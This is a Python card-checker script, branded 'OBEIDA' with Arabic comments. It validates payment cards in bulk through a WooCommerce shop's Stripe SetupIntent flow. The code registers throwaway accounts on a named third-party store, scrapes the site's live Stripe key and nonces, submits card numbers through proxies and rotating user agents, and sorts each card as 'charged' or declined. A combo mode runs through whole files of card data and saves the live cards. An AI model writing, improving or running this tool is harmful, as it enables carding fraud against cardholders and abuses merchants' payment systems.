"""
╔══════════════════════════════════════════════════════════════════════╗
║  STRIPE SETUPINTENT CHECKER — 𝙊𝘽𝙀𝙄𝘿𝘼 ☠                              ║
║  المطور: @VT_TS  |  القناة: @Obeidachkbot                                  ║
║  © جميع الحقوق محفوظة                                                ║
╚══════════════════════════════════════════════════════════════════════╝

ملف مفصول عن bot.py — يمكن استخدامه:
  1) كوحدة مكتبية:  from stripe_checker import check_card, classify, ...
  2) كسكربت مستقل:  python stripe_checker.py
"""

import re
import time
import uuid
import sys
import os
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple

try:
    import requests
    from user_agent import generate_user_agent
except ImportError:
    import subprocess
    subprocess.check_call([sys.executable, "-m", "pip", "install", "requests", "user-agent"])
    import requests
    from user_agent import generate_user_agent

# ─────────────────── إعدادات ───────────────────
LINK = "https://pkyboo.com"

# ─────────────────── الألوان (للاستخدام المستقل) ───────────────────
class C:
    RESET  = "\033[0m"
    BOLD   = "\033[1m"
    DIM    = "\033[2m"
    RED    = "\033[91m"
    GREEN  = "\033[92m"
    YELLOW = "\033[93m"
    BLUE   = "\033[94m"
    MAGENTA= "\033[95m"
    CYAN   = "\033[96m"
    WHITE  = "\033[97m"
    GRAY   = "\033[90m"
    BG_RED = "\033[41m"
    BG_GRN = "\033[42m"
    BG_BLK = "\033[40m"

# ─────────────────── الشعار ───────────────────
LOGO = f"""
{C.CYAN}{C.BOLD}
   ▄▄▄       ▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄   ▄▄▄▄▄▄▄▄
  ▐███▌     ▐████████▌ ▐████████▌ ▐████████▌ ▐████████▌
  ██████▄   ████▌  ████▌████▌  ████▌████▌  ████▌████▌  ████▌
 ████████▄  ████████▌ ████████▌ ████████▌ ████████▌
 ████▌ ████▌████▌  ████▌████▌  ████▌████▌  ████▌████▌  ████▌
 ████▌  ████▌████████▌ ▐████████▌ ▐████████▌ ▐████████▌
  ▀▀     ▀▀  ▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀   ▀▀▀▀▀▀▀▀
{C.RESET}
{C.MAGENTA}{C.BOLD}        ☠  𝙊𝘽𝙀𝙄𝘿𝘼 ☠  CARD CHECKER  ☠{C.RESET}
{C.YELLOW}   ─────────────────────────────────────────────────────{C.RESET}
{C.GREEN}   📢 قناة التيليجرام : {C.BOLD}@Obeidachkbot{C.RESET}
{C.GREEN}   👤 المطور          : {C.BOLD}@VT_TS{C.RESET}
{C.YELLOW}   ─────────────────────────────────────────────────────{C.RESET}
{C.GRAY}   ⚡ السرعة     ⚡ الدقة     ⚡ الاحترافية{C.RESET}
"""

# ─────────────────── رسائل الرفض ───────────────────
DECLINE_MESSAGES = (
    'Your card was declined.',
    'Your card could not be set up for future usage.',
    'Your card number is incorrect.',
    'Your card has expired.',
    'Your CVC number is incorrect.',
    'Your card does not support this type of purchase.',
    'Your card was declined. Your request was in live mode, but used a known test card.',
)

# ─────────────────── ثوابت عامة للبوت ───────────────────
STRIPE_CREDIT  = "𝙊𝘽𝙀𝙄𝘿𝘼 ☠ Stripe Checker"
STRIPE_CHANNEL = "@Obeidachkbot"
STRIPE_DEV     = "@VT_TS"

# ─────────────────── دوال مساعدة ───────────────────
def find(pattern, text):
    match = re.search(pattern, text)
    return match.group(1) if match else None


def classify(result: str):
    """تصنيف النتيجة — يعيد (status, color, icon)."""
    low = (result or "").lower()
    if result == "Approved":
        return "CHARGED", C.GREEN, "✅"
    if ("declined" in low or "incorrect" in low or "expired" in low
            or "could not" in low):
        return "DECLINED", C.RED, "❌"
    if ("no option" in low or "not found" in low or "empty" in low
            or "failed" in low or "timeout" in low or "error" in low):
        return "ERROR", C.YELLOW, "⚠️"
    return "UNKNOWN", C.MAGENTA, "❓"


def classify_simple(result: str):
    """تصنيف بدون ألوان (للاستخدام في البوت)."""
    low = (result or "").lower()
    if result == "Approved":
        return "CHARGED", "✅"
    if ("declined" in low or "incorrect" in low or "expired" in low
            or "could not" in low):
        return "DECLINED", "❌"
    if ("no option" in low or "not found" in low or "empty" in low
            or "failed" in low or "timeout" in low or "error" in low):
        return "ERROR", "⚠️"
    return "UNKNOWN", "❓"


def _fmt_proxy(p: str) -> str:
    """تحويل صيغة البروكسي إلى URL."""
    if not p:
        return ""
    p = p.strip()
    if p.startswith(("http://", "https://", "socks5://", "socks4://")):
        return p
    parts = p.split(":")
    if len(parts) == 2:
        return f"http://{p}"
    if len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return f"http://{p}"


def _parse_card(ccx: str) -> Optional[Tuple[str, str, str, str]]:
    """تحليل البطاقة — يعيد (number, month, year, cvc) أو None."""
    parts = [part.strip() for part in ccx.strip().split('|')]
    if len(parts) != 4:
        return None
    number, month, year, cvc = parts
    if '20' in year:
        year = year.split('20', 1)[1]
    return number, month, year, cvc


# ─────────────────── الدالة الرئيسية للفحص ───────────────────
def Paymnt(ccx: str, proxy: Optional[str] = None, timeout: int = 25) -> str:
    """
    فحص بطاقة عبر Stripe SetupIntent.
    نفس المنطق الأصلي — مع دعم بروكسي، timeout، و ProxyError صريح.

    Args:
        ccx: البطاقة بصيغة card|mm|yy|cvv
        proxy: بروكسي اختياري (http://host:port)
        timeout: مهلة كل طلب بالثواني

    Returns:
        'Approved' أو رسالة الرفض/الخطأ
    """
    parsed = _parse_card(ccx)
    if not parsed:
        return 'Invalid card format ⚠️'
    number, month, year, cvc = parsed

    user = generate_user_agent()
    session = requests.Session()
    session.headers['user-agent'] = user
    if proxy:
        px = _fmt_proxy(proxy)
        session.proxies = {"http": px, "https": px}

    # 1) جلب صفحة my-account
    try:
        page = session.get(f'{LINK}/my-account/', timeout=timeout).text
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.ConnectTimeout:
        return 'Connection timeout ⚠️'
    except requests.exceptions.ReadTimeout:
        return 'Read timeout ⚠️'
    except requests.exceptions.ConnectionError as e:
        return f'Connection error ⚠️ ({type(e).__name__})'
    except Exception as e:
        return f'Connection error ⚠️ ({type(e).__name__})'

    register_nonce = find(
        r'name="woocommerce-register-nonce" value="(.*?)"', page
    )
    if not register_nonce:
        return 'Page not found ⚠️'

    # 2) تسجيل حساب جديد
    try:
        session.post(f'{LINK}/my-account/', timeout=timeout, data={
            'username': f'u_{uuid.uuid4().hex[:8]}',
            'email': f'u_{uuid.uuid4().hex[:8]}@gmail.com',
            'password': f'P_{uuid.uuid4().hex[:8]}!',
            'woocommerce-register-nonce': register_nonce,
            'register': 'Register',
        })
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Registration error ⚠️ ({type(e).__name__})'
    except Exception as e:
        return f'Registration error ⚠️ ({type(e).__name__})'

    # 3) جلب صفحة إضافة طريقة الدفع
    try:
        page = session.get(
            f'{LINK}/my-account/add-payment-method/', timeout=timeout
        ).text
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Payment page error ⚠️ ({type(e).__name__})'
    except Exception as e:
        return f'Payment page error ⚠️ ({type(e).__name__})'

    public_key = find(r'(pk_live_[A-Za-z0-9_-]+)', page)
    if not public_key:
        return 'Registration failed or page not found ⚠️'

    account_id = find(r'(acct_[A-Za-z0-9_-]+)', page)
    account = f'&_stripe_account={account_id}' if account_id else ''

    ajax_nonce = (
        find(r'"createAndConfirmSetupIntentNonce":"(.*?)"', page)
        or find(r'"createSetupIntentNonce":"(.*?)"', page)
    )
    if not ajax_nonce:
        return 'The add key was not found ⚠️'

    # 4) إنشاء payment_method على Stripe
    try:
        stripe_response = session.post(
            'https://api.stripe.com/v1/payment_methods',
            timeout=timeout,
            headers={
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': user,
            },
            data={
                'type': 'card',
                'card[number]': number,
                'card[cvc]': cvc,
                'card[exp_year]': year,
                'card[exp_month]': month,
                'allow_redisplay': 'unspecified',
                'billing_details[address][postal_code]': '10080',
                'billing_details[address][country]': 'US',
                'payment_user_agent': 'stripe.js/6c35f76878; stripe-js-v3/6c35f76878; payment-element; deferred-intent',
                'key': f'{public_key}{account}',
            },
        ).json()
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Stripe API error ⚠️ ({type(e).__name__})'
    except Exception as e:
        return f'Stripe API error ⚠️ ({type(e).__name__})'

    payment_id = stripe_response.get('id')
    if not payment_id:
        return 'There is no option to add the Visa card details, or there is a problem with the website ⚠️'

    # 5) تأكيد SetupIntent
    try:
        response = session.post(
            f'{LINK}/wp-admin/admin-ajax.php',
            timeout=timeout,
            headers={
                'content-type': 'application/x-www-form-urlencoded',
                'referer': f'{LINK}/my-account/add-payment-method/',
                'origin': LINK,
                'user-agent': user,
            },
            data={
                'action': 'wc_stripe_create_and_confirm_setup_intent',
                'wc-stripe-payment-method': payment_id,
                'wc-stripe-payment-type': 'card',
                '_ajax_nonce': ajax_nonce,
            },
        )
    except requests.exceptions.ProxyError:
        return 'Proxy error ⚠️'
    except requests.exceptions.RequestException as e:
        return f'Confirm error ⚠️ ({type(e).__name__})'
    except Exception as e:
        return f'Confirm error ⚠️ ({type(e).__name__})'

    # 6) تحليل الرد
    try:
        payload = response.json()
    except ValueError:
        payload = {}

    if payload.get('success') is True:
        return 'Approved'

    message = ((payload.get('data') or {}).get('error') or {}).get('message')
    if message:
        return message

    body = response.text
    for text in DECLINE_MESSAGES:
        if text in body:
            return text

    return body[:200] if body else 'Empty response ⚠️'


# ─────────────────── اسم بديل (توافق) ───────────────────
check_card = Paymnt


# ─────────────────── الفحص اليدوي (واجهة CLI) ───────────────────
def manual_check():
    print(f"\n{C.CYAN}{C.BOLD}┌─── 🔍 الفحص اليدوي ───┐{C.RESET}")
    print(f"{C.GRAY}  الصيغة: {C.WHITE}رقم|شهر|سنة|CVV{C.RESET}")
    print(f"{C.GRAY}  مثال  : {C.WHITE}4242424242424242|12|28|123{C.RESET}\n")

    while True:
        try:
            card = input(f"{C.YELLOW}╰─➤ {C.WHITE}").strip()
            if not card:
                continue
            if card.lower() in ('q', 'exit', 'quit'):
                break

            print(f"{C.GRAY}  ⏳ جاري الفحص...{C.RESET}")
            result = Paymnt(card)
            status, color, icon = classify(result)

            print(f"{C.GRAY}  ────────────────────────────{C.RESET}")
            print(f"  {color}{C.BOLD}{icon} [{status}]{C.RESET} {C.WHITE}{card}{C.RESET}")
            print(f"  {color}   ↳ {result}{C.RESET}")
            print(f"{C.GRAY}  ────────────────────────────{C.RESET}\n")
            time.sleep(1.5)
        except KeyboardInterrupt:
            print(f"\n{C.RED}  👋 مع السلامة{C.RESET}")
            break
        except Exception as error:
            print(f"{C.RED}  [خطأ] {error}{C.RESET}\n")


# ─────────────────── الفحص الكومبو (واجهة CLI) ───────────────────
def combo_check():
    print(f"\n{C.CYAN}{C.BOLD}┌─── 📦 الفحص الكومبو ───┐{C.RESET}")
    print(f"{C.GRAY}  الملف يجب أن يحتوي كل سطر: {C.WHITE}رقم|شهر|سنة|CVV{C.RESET}")
    print(f"{C.GRAY}  مثال: {C.WHITE}cards.txt{C.RESET}\n")

    file_path = input(f"{C.YELLOW}╰─➤ مسار الملف: {C.WHITE}").strip()
    if not os.path.isfile(file_path):
        print(f"{C.RED}  ✗ الملف غير موجود!{C.RESET}")
        return

    with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        cards = [l.strip() for l in f if l.strip()]

    total = len(cards)
    if total == 0:
        print(f"{C.RED}  ✗ الملف فارغ!{C.RESET}")
        return

    ts = datetime.now().strftime('%Y%m%d_%H%M%S')
    out_good = f"charged_{ts}.txt"
    out_dead = f"declined_{ts}.txt"

    print(f"\n{C.CYAN}  📊 العدد الكلي: {C.WHITE}{total}{C.RESET}")
    print(f"{C.GREEN}  ✅ سليم  : {out_good}{C.RESET}")
    print(f"{C.RED}  ❌ مرفوض : {out_dead}{C.RESET}\n")

    charged = declined = errors = 0
    start_time = time.time()

    for i, card in enumerate(cards, 1):
        try:
            result = Paymnt(card)
            status, color, icon = classify(result)

            if status == "CHARGED":
                charged += 1
                with open(out_good, 'a', encoding='utf-8') as f:
                    f.write(f"{card} | {result}\n")
                print(f"{C.GREEN}  [{i}/{total}] {icon} CHARGED  → {card}{C.RESET}")
                print(f"{C.GREEN}         ↳ {result}{C.RESET}")
            elif status == "DECLINED":
                declined += 1
                with open(out_dead, 'a', encoding='utf-8') as f:
                    f.write(f"{card} | {result}\n")
                print(f"{C.RED}  [{i}/{total}] {icon} DECLINED → {card}{C.RESET}")
            else:
                errors += 1
                print(f"{C.YELLOW}  [{i}/{total}] {icon} {status}  → {card}{C.RESET}")
                print(f"{C.YELLOW}         ↳ {result}{C.RESET}")

            time.sleep(2)
        except KeyboardInterrupt:
            print(f"\n{C.RED}  ⏹️ تم الإيقاف يدوياً{C.RESET}")
            break
        except Exception as error:
            errors += 1
            print(f"{C.RED}  [{i}/{total}] [خطأ] {card} → {error}{C.RESET}")

    elapsed = time.time() - start_time
    print()
    print(f"{C.CYAN}{C.BOLD}  📊 ملخص النتائج{C.RESET}")
    print(f"  {C.GREEN}✅ سليم   : {C.BOLD}{charged}{C.RESET}")
    print(f"  {C.RED}❌ مرفوض  : {C.BOLD}{declined}{C.RESET}")
    print(f"  {C.YELLOW}⚠️ أخطاء  : {C.BOLD}{errors}{C.RESET}")
    print(f"  {C.GRAY}⏱️ الوقت  : {elapsed:.1f}s{C.RESET}")
    print(f"{C.GREEN}  📁 تم الحفظ في: {out_good} / {out_dead}{C.RESET}\n")


# ─────────────────── القائمة الرئيسية ───────────────────
def menu():
    while True:
        os.system('clear' if os.name == 'posix' else 'cls')
        print(LOGO)
        print(f"{C.CYAN}  ┌─────────────── القائمة ───────────────┐{C.RESET}")
        print(f"{C.CYAN}  │{C.RESET}  {C.BOLD}[1]{C.RESET} 🔍 الفحص اليدوي (بطاقة واحدة)")
        print(f"{C.CYAN}  │{C.RESET}  {C.BOLD}[2]{C.RESET} 📦 الفحص الكومبو (ملف كامل)")
        print(f"{C.CYAN}  │{C.RESET}  {C.BOLD}[3]{C.RESET} ℹ️  عن الأداة")
        print(f"{C.CYAN}  │{C.RESET}  {C.BOLD}[0]{C.RESET} 🚪 خروج")
        print(f"{C.CYAN}  └───────────────────────────────────────┘{C.RESET}")

        choice = input(f"{C.YELLOW}  ╰─➤ اختيارك: {C.WHITE}").strip()

        if choice == "1":
            manual_check()
            input(f"\n{C.GRAY}  اضغط Enter للعودة للقائمة...{C.RESET}")
        elif choice == "2":
            combo_check()
            input(f"\n{C.GRAY}  اضغط Enter للعودة للقائمة...{C.RESET}")
        elif choice == "3":
            print(f"{C.CYAN}{C.BOLD}  ℹ️  عن الأداة{C.RESET}\n")
            print(f"  {C.YELLOW}الاسم   :{C.RESET} 𝙊𝘽𝙀𝙄𝘿𝘼 ☠")
            print(f"  {C.YELLOW}المطور  :{C.RESET} @VT_TS")
            print(f"  {C.YELLOW}القناة  :{C.RESET} @Obeidachkbot")
            print(f"  {C.YELLOW}السكربت :{C.RESET} Stripe SetupIntent Checker")
            input(f"{C.GRAY}  اضغط Enter للعودة...{C.RESET}")
        elif choice == "0":
            print(f"\n{C.CYAN}{C.BOLD}  ☠ 𝙊𝘽𝙀𝙄𝘿𝘼 ☠ وداعاً{C.RESET}\n")
            sys.exit(0)
        else:
            print(f"{C.RED}  ✗ اختيار خاطئ!{C.RESET}")
            time.sleep(1)


if __name__ == '__main__':
    try:
        menu()
    except KeyboardInterrupt:
        print(f"\n{C.RED}  👋 تم الإيقاف{C.RESET}")
